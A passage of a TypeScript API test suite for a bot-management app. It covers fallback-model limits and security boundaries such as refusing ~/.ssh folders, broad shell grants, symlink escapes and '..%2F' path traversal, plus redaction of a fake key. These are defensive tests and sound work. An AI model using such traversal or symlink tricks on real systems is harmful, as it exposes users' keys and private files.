      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("lets a chain shrink and then refuses to grow it back past the cap", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Cap Shrink" })).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "fake", model: "p", fallbacks: chain("a", "b", "c") },
      })).status).toBe(200);
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "fake", model: "p", fallbacks: chain("a") },
      })).status).toBe(200);
      expect(await fallbacksOf(bot.id)).toEqual(["a"]);
      const grow = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "fake", model: "p", fallbacks: chain("a", "b", "c", "d") },
      });
      expect(grow.status).toBe(400);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("holds a task override to the cap too: a task with none of its own gets no grandfathering", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Cap Task" })).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "fake", model: "p", fallbacks: chain("a", "b", "c") },
      })).status).toBe(200);
      const taskPath = `/api/bots/${bot.id}/tasks/${bot.threadId}`;
      const four = await api("PATCH", taskPath, {
        modelSelection: { instanceId: "fake", model: "p", fallbacks: chain("a", "b", "c", "d") },
      });
      expect(four.status).toBe(400);
      expect(four.body.error).toMatch(/at most 3 fallback/);
      const three = await api("PATCH", taskPath, {
        modelSelection: { instanceId: "fake", model: "p", fallbacks: chain("a", "b", "c") },
      });
      expect(three.status).toBe(200);
      expect(three.body.task.modelSelection.fallbacks).toHaveLength(3);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("applies the cap to a new bot's chain too", async () => {
    const over = await api("POST", "/api/bots", {
      name: "Cap Create Four",
      modelSelection: { instanceId: "fake", model: "p", fallbacks: chain("a", "b", "c", "d") },
    });
    expect(over.status).toBe(400);
    expect(over.body.error).toMatch(/at most 3 fallback/);

    const ok = await api("POST", "/api/bots", {
      name: "Cap Create Three",
      modelSelection: { instanceId: "fake", model: "p", fallbacks: chain("a", "b", "c") },
    });
    expect(ok.status).toBe(201);
    expect(await fallbacksOf(ok.body.bot.id)).toEqual(["a", "b", "c"]);
    await api("DELETE", `/api/bots/${ok.body.bot.id}`);
  });
});

describe("POST /api/bots/apply-model-defaults (fixed fallback places)", () => {
  const fallback = (model: string) => ({ instanceId: "fake", model });
  const botWithChain = async (name: string, ...models: string[]) => {
    const bot = (await api("POST", "/api/bots", { name })).body.bot;
    const set = await api("PATCH", `/api/bots/${bot.id}`, {
      modelSelection: { instanceId: "fake", model: "p", fallbacks: models.map(fallback) },
    });
    expect(set.status).toBe(200);
    return bot.id as string;
  };
  const fallbacksOf = async (id: string): Promise<string[]> => {
    const bot = (await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === id);
    return (bot.modelSelection.fallbacks ?? []).map((f: { model: string }) => f.model);
  };

  it("writes Fallback 2 alone at position 1 and leaves Fallback 1 and 3 alone", async () => {
    // The old route compacted the filled slots with push(), so a value chosen
    // only for Fallback 2 was written over every bot's Fallback 1.
    const id = await botWithChain("Place Two", "a", "b", "c");
    try {
      const apply = await api("POST", "/api/bots/apply-model-defaults", {
        slots: { fallbacks: [null, fallback("y"), null] },
      });
      expect(apply.status).toBe(200);
      expect(await fallbacksOf(id)).toEqual(["a", "y", "c"]);
    } finally {
      await api("DELETE", `/api/bots/${id}`);
    }
  });

  it("writes a lone Fallback 3 at position 2 on a bot that has three", async () => {
    const id = await botWithChain("Place Three", "a", "b", "c");
    try {
      const apply = await api("POST", "/api/bots/apply-model-defaults", {
        slots: { fallbacks: [null, null, fallback("z")] },
      });
      expect(apply.status).toBe(200);
      expect(await fallbacksOf(id)).toEqual(["a", "b", "z"]);
    } finally {
      await api("DELETE", `/api/bots/${id}`);
    }
  });

  it("writes all three places by position, and never grows a chain past three", async () => {
    const id = await botWithChain("Place All", "a");
    try {
      const apply = await api("POST", "/api/bots/apply-model-defaults", {
        slots: { fallbacks: [fallback("x"), fallback("y"), fallback("z")] },
      });
      expect(apply.status).toBe(200);
      expect(await fallbacksOf(id)).toEqual(["x", "y", "z"]);
    } finally {
      await api("DELETE", `/api/bots/${id}`);
    }
  });

  it("extends a short chain by one, and fills several places in turn", async () => {
    const id = await botWithChain("Place Short", "a");
    try {
      // Fallback 2 on a bot with one fallback IS its Fallback 2.
      const next = await api("POST", "/api/bots/apply-model-defaults", {
        slots: { fallbacks: [null, fallback("y"), null] },
      });
      expect(next.status).toBe(200);
      expect(next.body.skipped.map((entry: { id: string }) => entry.id)).not.toContain(id);
      expect(await fallbacksOf(id)).toEqual(["a", "y"]);

      // Fallback 2 and 3 together leave nothing empty between them.
      const both = await api("POST", "/api/bots/apply-model-defaults", {
        slots: { fallbacks: [null, fallback("y2"), fallback("z")] },
      });
      expect(both.status).toBe(200);
      expect(await fallbacksOf(id)).toEqual(["a", "y2", "z"]);
    } finally {
      await api("DELETE", `/api/bots/${id}`);
    }
  });

  it("skips a bot whose chain would be left with a gap, names the empty place, and changes nothing on it", async () => {
    // The Sentry finding on #737: a lone Fallback 3 on a bot with one fallback
    // used to be pushed to the end, landing on Fallback 2.  The bot that can
    // take it gets it; the bot that cannot keeps everything — its primary
    // included — and is named with the reason.
    const short = await botWithChain("Gap Short", "a");
    const full = await botWithChain("Gap Full", "a", "b", "c");
    try {
      const apply = await api("POST", "/api/bots/apply-model-defaults", {
        slots: {
          primary: { instanceId: "fake", model: "new-primary" },
          fallbacks: [null, null, fallback("z")],
        },
      });
      expect(apply.status).toBe(200);
      const skipped = apply.body.skipped.find((entry: { id: string }) => entry.id === short);
      expect(skipped?.reason).toBe("Fallback 2 is empty, so Fallback 3 cannot be set");
      expect(apply.body.skipped.map((entry: { id: string }) => entry.id)).not.toContain(full);

      expect(await fallbacksOf(short)).toEqual(["a"]);
      expect(await fallbacksOf(full)).toEqual(["a", "b", "z"]);
      const bots = (await api("GET", "/api/bots?messages=0")).body.bots;
      const modelOf = (id: string) => bots.find((b: { id: string }) => b.id === id).modelSelection.model;
      expect(modelOf(short)).toBe("p");
      expect(modelOf(full)).toBe("new-primary");
    } finally {
      await api("DELETE", `/api/bots/${short}`);
      await api("DELETE", `/api/bots/${full}`);
    }
  });

  it("still reads the older secondary, fallback1 and fallback2 names, by position", async () => {
    const id = await botWithChain("Place Legacy", "a", "b", "c");
    try {
      // `fallback1` is position 1 (Fallback 2), not the first filled slot.
      const apply = await api("POST", "/api/bots/apply-model-defaults", {
        slots: { fallback1: fallback("y") },
      });
      expect(apply.status).toBe(200);
      expect(await fallbacksOf(id)).toEqual(["a", "y", "c"]);
    } finally {
      await api("DELETE", `/api/bots/${id}`);
    }
  });

  it("clears a place only when the request confirms it, and later entries move up", async () => {
    const id = await botWithChain("Place Clear", "a", "b", "c");
    try {
      const unconfirmed = await api("POST", "/api/bots/apply-model-defaults", {
        slots: { fallbacks: [null, { clear: true }, null] },
      });
      expect(unconfirmed.status).toBe(400);
      expect(unconfirmed.body.error).toMatch(/confirmClear/);
      expect(await fallbacksOf(id)).toEqual(["a", "b", "c"]);

      const confirmed = await api("POST", "/api/bots/apply-model-defaults", {
        slots: { fallbacks: [null, { clear: true }, null] },
        confirmClear: true,
      });
      expect(confirmed.status).toBe(200);
      expect(await fallbacksOf(id)).toEqual(["a", "c"]);
    } finally {
      await api("DELETE", `/api/bots/${id}`);
    }
  });

  it("rejects a fallbacks list that is not an array, is too long, or mixes both shapes", async () => {
    const notArray = await api("POST", "/api/bots/apply-model-defaults", { slots: { fallbacks: "x" } });
    expect(notArray.status).toBe(400);
    const tooLong = await api("POST", "/api/bots/apply-model-defaults", {
      slots: { fallbacks: [null, null, null, fallback("w")] },
    });
    expect(tooLong.status).toBe(400);
    expect(tooLong.body.error).toMatch(/at most 3 places/);
    const both = await api("POST", "/api/bots/apply-model-defaults", {
      slots: { fallbacks: [fallback("x")], fallback1: fallback("y") },
    });
    expect(both.status).toBe(400);
    const badEntry = await api("POST", "/api/bots/apply-model-defaults", {
      slots: { fallbacks: [{ instanceId: "fake" }] },
    });
    expect(badEntry.status).toBe(400);
  });
});

describe("trust boundaries: phone-originated room folders, coarse always-allow, and the packaged UI folder", () => {
  const phone = { "x-botfleet-companion": "1" };
  type PhoneApiBody = {
    cwd?: string | null;
    extraCwds?: string[];
    alwaysAllow?: string[];
  };

  // SAFETY: the harness answers JSON on every route this test calls, and the
  // body shapes are asserted at the point of use.
  const apiAs = async (
    headers: Record<string, string>,
    method: string,
    path: string,
    payload?: PhoneApiBody,
  ): Promise<{ status: number; body: any }> => {
    const requestHeaders: Record<string, string> = { ...headers };
    if (payload) requestHeaders["content-type"] = "application/json";
    const res = await fetch(`${BASE}${path}`, {
      method,
      headers: requestHeaders,
      body: payload ? JSON.stringify(payload) : undefined,
    });
    return { status: res.status, body: await res.json() };
  };

  it("confines a phone's room folder to what this computer already shares, and refuses key stores", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "From the phone", memberIds: [bot.id] })).body.group;
    const project = realpathSync(mkdtempSync(join(tmpdir(), "omb-phone-project-")));
    const nested = join(project, "src");
    mkdirSync(nested);
    const ssh = join(home, ".ssh");
    mkdirSync(ssh, { recursive: true });
    const workspaces = join(home, ".botfleet", "workspaces");
    mkdirSync(workspaces, { recursive: true });
    try {
      // nobody on the computer granted this folder yet
      const refused = await apiAs(phone, "PATCH", `/api/groups/${room.id}`, { cwd: project });
      expect(refused.status).toBe(403);
      expect(refused.body.error).toMatch(/not one this computer already shares/);
      expect(refused.body.error).toMatch(/on your computer/);

      // the desktop picker is not confined
      const granted = await api("PATCH", `/api/groups/${room.id}`, { cwd: project });
      expect(granted.status).toBe(200);
      expect(granted.body.group.cwd).toBe(project);

      // now the phone may reuse or narrow within it
      const narrowed = await apiAs(phone, "PATCH", `/api/groups/${room.id}`, { cwd: nested });
      expect(narrowed.status).toBe(200);
      expect(narrowed.body.group.cwd).toBe(nested);

      // keys and BotFleet's own state stay off-limits — loudly, not silently dropped
      const keys = await apiAs(phone, "PATCH", `/api/groups/${room.id}`, { extraCwds: [nested, ssh] });
      expect(keys.status).toBe(403);
      expect(keys.body.error).toMatch(/keys or BotFleet/);
      expect((await apiAs(phone, "PATCH", `/api/groups/${room.id}`, { cwd: join(home, ".botfleet") })).status).toBe(403);

      // the app-owned workspaces under it are a root of their own
      expect((await apiAs(phone, "PATCH", `/api/groups/${room.id}`, { cwd: workspaces })).status).toBe(200);

      // clearing is never a widening
      const cleared = await apiAs(phone, "PATCH", `/api/groups/${room.id}`, { cwd: null });
      expect(cleared.status).toBe(200);
      expect(cleared.body.group).not.toHaveProperty("cwd");
    } finally {
      await api("DELETE", `/api/groups/${room.id}`);
      await api("DELETE", `/api/bots/${bot.id}`);
      rmSync(project, { recursive: true, force: true });
    }
  });

  it("refuses unscoped native shell grants and accepts a named disposable-computer grant", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const hostCoarse = await api("PATCH", `/api/bots/${bot.id}`, {
        alwaysAllow: ["Bash:git", "local-computer:Bash:bash"],
      });
      expect(hostCoarse.status).toBe(400);
      expect(hostCoarse.body.error).toMatch(/every shell command/);

      const nativeCoarse = await api("PATCH", `/api/bots/${bot.id}`, { alwaysAllow: ["Bash:git", "Bash:bash"] });
      expect(nativeCoarse.status).toBe(400);
      expect(nativeCoarse.body.error).toMatch(/every shell command/);

      const remoteKey = "mcp__computer_shared_vm__bash:bash";
      const virtualCoarse = await api("PATCH", `/api/bots/${bot.id}`, { alwaysAllow: ["Bash:git", remoteKey] });
      expect(virtualCoarse.status).toBe(200);
      expect(virtualCoarse.body.bot.alwaysAllow).toEqual(["Bash:git", remoteKey]);

      const direct = await api("POST", `/api/bots/${bot.id}/always-allow`, { allowKey: "Bash:sh" });
      expect(direct.status).toBe(400);
      expect(direct.body.error).toMatch(/every shell command/);

      const narrowWithoutCard = await api("POST", `/api/bots/${bot.id}/always-allow`, { allowKey: "Bash:git" });
      expect(narrowWithoutCard.status).toBe(409);
      expect(narrowWithoutCard.body.error).toMatch(/not on a pending approval/);

      const narrow = await api("PATCH", `/api/bots/${bot.id}`, { alwaysAllow: ["Bash:git"] });
      expect(narrow.status).toBe(200);
      expect(narrow.body.bot.alwaysAllow).toEqual(["Bash:git"]);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("keeps single-mount disposable-computer grants through the generic PATCH route", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const disposableKey = "mcp__computer__bash:bash";
      const saved = await api("PATCH", `/api/bots/${bot.id}`, { alwaysAllow: [disposableKey] });
      expect(saved.status).toBe(200);
      expect(saved.body.bot.alwaysAllow).toEqual([disposableKey]);

      // a later unrelated save carrying the same list must not filter it out
      const carried = await api("PATCH", `/api/bots/${bot.id}`, {
        alwaysAllow: [disposableKey],
        hidden: true,
      });
      expect(carried.status).toBe(200);
      expect(carried.body.bot.alwaysAllow).toEqual([disposableKey]);

      // native and local-computer coarse keys stay refused
      const refused = await api("PATCH", `/api/bots/${bot.id}`, { alwaysAllow: ["Bash:bash"] });
      expect(refused.status).toBe(400);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("does not follow a symlink out of the packaged UI folder", async () => {
    const secret = join(home, "not-for-the-browser.txt");
    writeFileSync(secret, "top secret");
    const link = join(staticDir, "assets", "leak.txt");
    try {
      symlinkSync(secret, link);
    } catch {
      return; // no symlink permission on this runner
    }
    const leaked = await fetch(`${BASE}/assets/leak.txt`);
    expect(leaked.status).toBe(200);
    // the SPA fallback, never the target
    expect(await leaked.text()).toContain("Packaged BotFleet");
    const inside = await fetch(`${BASE}/assets/smoke.css`);
    expect(await inside.text()).toContain("color: white");
  });

  it("keeps multi-byte UTF-8 intact when a JSON body splits across TCP chunks", async () => {
    // A raw socket is the only way to control TCP chunk boundaries; fetch
    // and http.request both coalesce small writes.
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const title = "héllo 🙂 wörld";
      const payload = Buffer.from(JSON.stringify({ title }), "utf8");
      const emojiAt = payload.indexOf(0xf0); // first byte of the 4-byte emoji
      expect(emojiAt).toBeGreaterThan(0);
      const first = payload.subarray(0, emojiAt + 2);
      const second = payload.subarray(emojiAt + 2);
      const raw = await new Promise<string>((resolve, reject) => {
        const socket = connect(PORT, "127.0.0.1");
        let response = "";
        socket.setEncoding("utf8");
        socket.on("data", (chunk) => (response += chunk));
        socket.on("end", () => resolve(response));
        socket.on("error", reject);
        socket.on("connect", () => {
          socket.write(
            `POST /api/bots/${bot.id}/tasks HTTP/1.1\r\nHost: 127.0.0.1:${PORT}\r\nContent-Type: application/json\r\nContent-Length: ${payload.length}\r\nConnection: close\r\n\r\n`,
          );
          socket.write(first);
          setTimeout(() => {
            socket.write(second);
            socket.end();
          }, 25);
        });
      });
      expect(raw.startsWith("HTTP/1.1 201")).toBe(true);
      expect(raw).toContain(title);
      expect(raw).not.toContain("\uFFFD");
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("redacts secrets from runtime events on the SSE stream and the replay buffer", async () => {
    const secret = "ak9999999999999999999999999999999"; // matches the wrapper's canned reply
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      // Disabled instances stop dispatching after a mid-suite fleet rebuild;
      // enable explicitly, the same pattern the failover tests use.
      expect((await api("PATCH", "/api/instances/secretEcho", { enabled: true })).status).toBe(200);
      const secretEcho = (await api("GET", "/api/instances")).body.instances.find((i: { instanceId: string }) => i.instanceId === "secretEcho");
      const patch = await api("PATCH", `/api/bots/${bot.id}`, { modelSelection: { instanceId: "secretEcho", model: secretEcho?.models?.default }, computers: [] });
      expect(patch.status).toBe(200);
      const sse = await openSse(`${BASE}/api/events`);
      try {
        expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "tell me the key" })).status).toBe(202);
        const wantsSecretFrame = (f: any) =>
          f.kind === "runtime" && f.event?.type === "item.completed" && f.event?.itemType === "assistant_text" &&
          typeof f.event?.text === "string" && f.event.text.includes("the key is");
        const frame = await sse.until(wantsSecretFrame, 15_000);
        expect(frame.event.text).toContain("redacted");
        expect(JSON.stringify(frame)).not.toContain(secret);
        // streamed deltas on the live stream are redacted too
        const deltas = sse.frames.filter((f: any) => f.kind === "runtime" && f.event?.type === "content.delta");
        expect(deltas.length).toBeGreaterThan(0);
        expect(JSON.stringify(deltas)).not.toContain(secret);
        expect(JSON.stringify(deltas)).toContain("redacted");
        // the replay buffer must hold the redacted copy too
        const hello = sse.frames.find((f: any) => f.kind === "hello");
        const cursor = `${hello.cursor.split(":")[0]}:${frame.seq - 1}`;
        const replayed = await openSse(`${BASE}/api/events?since=${encodeURIComponent(cursor)}`);
        try {
          const replay = await replayed.until(wantsSecretFrame, 15_000);
          expect(replay.event.text).toContain("redacted");
          expect(JSON.stringify(replay)).not.toContain(secret);
        } finally {
          replayed.close();
        }
      } finally {
        sse.close();
      }
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      // the test enabled this instance explicitly; leave the fleet as it
      // was found so later suites rebuild from a disabled baseline
      await api("PATCH", "/api/instances/secretEcho", { enabled: false });
    }
  });
});

describe("a step's full input and output, and injected context, over HTTP", () => {
  type Tool = { name: string; ok?: boolean; itemId?: string; turnId?: string; detail?: string; target?: string };
  type Msg = { id: string; role: string; kind: string; text?: string; tool?: Tool; contextInjections?: Array<{ id: string; source: string; preview: string; bytes: number }> };
  const transcript = async (threadId: string) =>
    (await api("GET", `/api/threads/${threadId}/messages?limit=200`)).body.messages as Msg[];
  const eventsLog = (threadId: string) => {
    const file = join(home, ".botfleet", "events", `${threadId}.ndjson`);
    return existsSync(file) ? readFileSync(file, "utf8") : "";
  };
  const SECRET = "ak9999999999999999999999999999999"; // the fake CLI prints it inside its tool result

  /** One bot on the tool-IO engine, one finished turn, and the thread's ids. */
  const runTurn = async (text: string, bot: { id: string }, extra: Record<string, unknown> = {}) => {
    const sse = await openSse(`${BASE}/api/events`);
    try {
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text, ...extra })).status).toBe(202);
      await sse.until((f: any) => f.kind === "runtime" && f.event?.type === "turn.completed", 20_000);
      return sse.frames;
    } finally {
      sse.close();
    }
  };
  const selectToolIoEngine = async (botId: string) => {
    expect((await api("PATCH", "/api/instances/toolIo", { enabled: true })).status).toBe(200);
    const instance = (await api("GET", "/api/instances")).body.instances.find((i: { instanceId: string }) => i.instanceId === "toolIo");
    const patch = await api("PATCH", `/api/bots/${botId}`, { modelSelection: { instanceId: "toolIo", model: instance?.models?.default }, computers: [] });
    expect(patch.status).toBe(200);
  };

  it("serves a step's whole input and output on demand, redacted, and keeps them off the wire, the event log and the transcript", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      await selectToolIoEngine(bot.id);
      const frames = await runTurn("run the thing", bot);

      // the transcript row carries the keys and the clipped headline, never the payload
      const messages = await transcript(bot.threadId);
      const row = messages.find((m) => m.tool?.name === "Bash")!;
      expect(row.tool?.itemId).toBe("tu-1");
      expect(typeof row.tool?.turnId).toBe("string");
      expect(row.tool?.target).toBe("echo hi");
      expect(JSON.stringify(messages)).not.toContain("TAIL-INPUT-MARKER");
      expect(JSON.stringify(messages)).not.toContain("TAIL-OUTPUT-MARKER");

      // the wire never carries an `io` capture or the tail of a result
      expect(JSON.stringify(frames)).not.toContain("TAIL-INPUT-MARKER");
      expect(JSON.stringify(frames)).not.toContain("TAIL-OUTPUT-MARKER");
      expect(frames.some((f: any) => f.kind === "runtime" && "io" in (f.event ?? {}))).toBe(false);
      // nor does the canonical event log
      const logged = await vi_waitFor(() => eventsLog(bot.threadId), (log) => log.includes('"type":"turn.completed"'));
      expect(logged).toContain("tu-1");
      expect(logged).not.toContain("TAIL-INPUT-MARKER");
      expect(logged).not.toContain("TAIL-OUTPUT-MARKER");

      // opening the row reads the whole thing
      const turnId = row.tool!.turnId!;
      const io = await api("GET", `/api/threads/${bot.threadId}/items/tu-1/io?turnId=${turnId}`);
      expect(io.status).toBe(200);
      expect(io.body.itemId).toBe("tu-1");
      expect(io.body).not.toHaveProperty("scopedToTurn");
      expect(io.body).not.toHaveProperty("threadId");
      expect(io.body.input.text).toBe('{\n  "command": "echo hi",\n  "stdin": "TAIL-INPUT-MARKER"\n}');
      expect(io.body.output.text).toContain("TAIL-OUTPUT-MARKER");
      expect(io.body.output.text).toContain("p".repeat(400));
      expect(io.body.output.truncated).toBe(false);
      // redacted with the wire's own pass, at write and at read
      expect(io.body.output.text).toContain("redacted");
      expect(JSON.stringify(io.body)).not.toContain(SECRET);
      // the side store on disk never held it either
      const stored = readFileSync(join(home, ".botfleet", "item-io", `${bot.threadId}.ndjson`), "utf8");
      expect(stored).not.toContain(SECRET);

      // an id shared across turns narrows by turn; a different turn finds nothing
      expect((await api("GET", `/api/threads/${bot.threadId}/items/tu-1/io`)).status).toBe(200);
      expect((await api("GET", `/api/threads/${bot.threadId}/items/tu-1/io?turnId=some-other-turn`)).status).toBe(404);

      // Explicit turn scope returns only the exact turn record, even when a
      // legacy record for the same item sits immediately before it.
      const storePath = join(home, ".botfleet", "item-io", `${bot.threadId}.ndjson`);
      writeFileSync(storePath, [
        JSON.stringify({ v: 1, at: "2026-01-01T00:00:00.000Z", itemId: "scope-fixture", input: { text: "legacy input", truncated: false, length: 12 } }),
        JSON.stringify({ v: 1, at: "2026-01-02T00:00:00.000Z", itemId: "scope-fixture", turnId: "turn-scoped", output: { text: "scoped output", truncated: false, length: 13 } }),
        "",
      ].join("\n"), { flag: "a" });
      const scoped = await api("GET", `/api/threads/${bot.threadId}/items/scope-fixture/io?scope=turn&turnId=turn-scoped`);
      expect(scoped.status).toBe(200);
      expect(scoped.body).toMatchObject({
        itemId: "scope-fixture",
        turnId: "turn-scoped",
        at: "2026-01-02T00:00:00.000Z",
        output: { text: "scoped output" },
        threadId: bot.threadId,
        scopedToTurn: true,
      });
      expect(scoped.body).not.toHaveProperty("input");
      const invalidQueries = [
        "scope=turn",
        "scope=turn&turnId=",
        "scope=turn&turnId=turn-scoped&turnId=other",
        "scope=turn&scope=turn&turnId=turn-scoped",
        "scope=other&turnId=turn-scoped",
        "scope=&turnId=turn-scoped",
        "turnId=turn-scoped&%74urnId=other",
        "turnId=a%20b",
        "turnId=%E0%A4%A",
        "turnId=" + "a".repeat(201),
        "scpoe=turn&turnId=turn-scoped",
      ];
      for (const query of invalidQueries) {
        const response = await api("GET", `/api/threads/${bot.threadId}/items/scope-fixture/io?${query}`);
        expect(response.status, query).toBe(400);
      }
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      await api("PATCH", "/api/instances/toolIo", { enabled: false });
    }
  }, 40_000);

  it("holds the route to the events route's gate and validates what it is given", async () => {
    const bot = (await api("GET", "/api/bots")).body.bots[0];
    const unknownThread = await api("GET", "/api/threads/not-a-thread/items/tu-1/io");
    expect(unknownThread.status).toBe(404);
    expect(unknownThread.body.error).toBe("no such thread");
    // a step that was never recorded is a 404 that says so, not an empty 200
    const missing = await api("GET", `/api/threads/${bot.threadId}/items/never-ran/io`);
    expect(missing.status).toBe(404);
    expect(missing.body.error).toContain("no input or output was recorded");
    // a malformed id or turn is refused before any file is opened
    expect((await api("GET", `/api/threads/${bot.threadId}/items/%E0%A4%A/io`)).status).toBe(400);
    expect((await api("GET", `/api/threads/${bot.threadId}/items/tu-1/io?turnId=a%20b`)).status).toBe(400);
    expect((await api("GET", `/api/threads/${bot.threadId}/items/${"i".repeat(300)}/io`)).status).toBe(400);
    // read-only
    expect((await api("POST", `/api/threads/${bot.threadId}/items/tu-1/io`, {})).status).not.toBe(200);
    // a path that tries to leave the thread's folder is not a thread id
    expect((await api("GET", "/api/threads/..%2F..%2Fconfig/items/tu-1/io")).status).toBe(404);
  });

  it("records what the harness injected into a turn, without putting its text on the message", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      await selectToolIoEngine(bot.id);
      const memoryFile = join(home, ".botfleet", "workspaces", bot.id, "MEMORY.md");
      mkdirSync(dirname(memoryFile), { recursive: true });
      writeFileSync(memoryFile, `likes tea\nhates meetings\n${"m".repeat(300)}\nINJECTED-TAIL-MARKER\n`);

      const frames = await runTurn("hello", bot);
      const first = (await transcript(bot.threadId)).find((m) => m.role === "user")!;
      const memory = first.contextInjections?.find((c) => c.source === "memory");
      expect(memory).toBeDefined();
      expect(memory!.preview.startsWith("likes tea hates meetings")).toBe(true);
      expect(memory!.preview.length).toBeLessThanOrEqual(160);
      expect(memory!.bytes).toBeGreaterThan(300);
      // the message holds a one-line preview and a size, never the text
      expect(JSON.stringify(first)).not.toContain("INJECTED-TAIL-MARKER");

      // the Trajectory's door: a runtime event with the preview and no full text
      const event = frames.find((f: any) => f.kind === "runtime" && f.event?.type === "context.injected")?.event;
      expect(event).toMatchObject({ source: "memory", itemId: memory!.id, bytes: memory!.bytes });
      expect(JSON.stringify(frames)).not.toContain("INJECTED-TAIL-MARKER");
      expect(eventsLog(bot.threadId)).toContain('"type":"context.injected"');
      expect(eventsLog(bot.threadId)).not.toContain("INJECTED-TAIL-MARKER");

      // and it survives the trip back: a reload reads history from the events
      // route, and both the Trajectory read and the Inspector read must return it
      for (const query of ["view=trajectory&limit=200", "limit=200"]) {
        const history = await api("GET", `/api/threads/${bot.threadId}/events?${query}`);
        expect(history.status).toBe(200);
        const injected = history.body.entries.find(
          (entry: any) => entry.kind === "runtime" && entry.data?.type === "context.injected" && entry.data.itemId === memory!.id,
        );
        expect(injected?.data).toMatchObject({ source: "memory", bytes: memory!.bytes });
        // the runtime records hold the preview only.  The Inspector read also
        // carries the provider's own native tee, which is the real prompt.
        const runtimeOnly = history.body.entries.filter((entry: { kind: string }) => entry.kind === "runtime");
        expect(JSON.stringify(runtimeOnly)).not.toContain("INJECTED-TAIL-MARKER");
      }

      // opening the row reads the full text the model was given
      const io = await api("GET", `/api/threads/${bot.threadId}/items/${memory!.id}/io`);
      expect(io.status).toBe(200);
      expect(io.body.text.text).toContain("INJECTED-TAIL-MARKER");
      expect(io.body.text.text.startsWith("likes tea\nhates meetings")).toBe(true);

      // memory that has not changed is not re-announced on every message...
      await runTurn("and again", bot);
      const second = (await transcript(bot.threadId)).filter((m) => m.role === "user")[1]!;
      expect(second.contextInjections?.some((c) => c.source === "memory") ?? false).toBe(false);
      // ...but is when it changes
      writeFileSync(memoryFile, "likes coffee now\n");
      await runTurn("once more", bot);
      const third = (await transcript(bot.threadId)).filter((m) => m.role === "user")[2]!;
      expect(third.contextInjections?.find((c) => c.source === "memory")?.preview).toBe("likes coffee now");
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      await api("PATCH", "/api/instances/toolIo", { enabled: false });
    }
  }, 60_000);

  it("records the quoted message a reply adds to the prompt", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      await selectToolIoEngine(bot.id);
      await runTurn("the launch is on Friday", bot);
      const earlier = (await transcript(bot.threadId)).find((m) => m.role === "user")!;
      await runTurn("are you sure?", bot, { replyToId: earlier.id });
      const reply = (await transcript(bot.threadId)).filter((m) => m.role === "user")[1]!;
      const quote = reply.contextInjections?.find((c) => c.source === "reply");
      expect(quote).toBeDefined();
      const io = await api("GET", `/api/threads/${bot.threadId}/items/${quote!.id}/io`);
      expect(io.body.text.text).toContain("the launch is on Friday");
      // what the person typed is not part of what was injected
      expect(io.body.text.text).not.toContain("are you sure?");
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      await api("PATCH", "/api/instances/toolIo", { enabled: false });
    }
  }, 60_000);

  it("records the quoted message a reply adds to the prompt when the reply also carries file comments", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      await selectToolIoEngine(bot.id);
      await runTurn("the launch is on Friday", bot);
      const earlier = (await transcript(bot.threadId)).find((m) => m.role === "user")!;
      await runTurn('are you sure?\n\n<attached-file path="/tmp/notes.md" />', bot, {
        replyToId: earlier.id,
        fileComments: [{
          kind: "file",
          path: "/tmp/notes.md",
          name: "notes.md",
          anchor: { kind: "lines", start: 12, end: 18 },
          quote: "the exact selected text",
          note: "say what this means",
        }],
      });
      const reply = (await transcript(bot.threadId)).filter((m) => m.role === "user")[1]!;
      const quote = reply.contextInjections?.find((c) => c.source === "reply");
      // The comments block is appended after the typed text, so a reply draft
      // read from the wrong string would end with nothing and vanish.
      expect(quote).toBeDefined();
      const io = await api("GET", `/api/threads/${bot.threadId}/items/${quote!.id}/io`);
      expect(io.body.text.text).toContain("the launch is on Friday");
      expect(io.body.text.text).not.toContain("are you sure?");
      expect(io.body.text.text).not.toContain("<file-comments>");
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      await api("PATCH", "/api/instances/toolIo", { enabled: false });
    }
  }, 60_000);

  it("records a message's injections once when a model fallback dispatches it again", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      await selectToolIoEngine(bot.id);
      // the primary crashes before it says anything, so the same message is
      // dispatched again on the fallback and its prompt is assembled a second
      // time — selecting the same skill, which a trigger term in the text picks
      const instances = (await api("GET", "/api/instances")).body.instances;
      const crasher = instances.find((i: { instanceId: string }) => i.instanceId === "crasher");
      const toolIo = instances.find((i: { instanceId: string }) => i.instanceId === "toolIo");
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "crasher",
          model: crasher.models.default,
          fallbacks: [{ instanceId: "toolIo", model: toolIo.models.default }],
        },
      })).status).toBe(200);
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "use adb on my phone to list the apps" })).status).toBe(202);
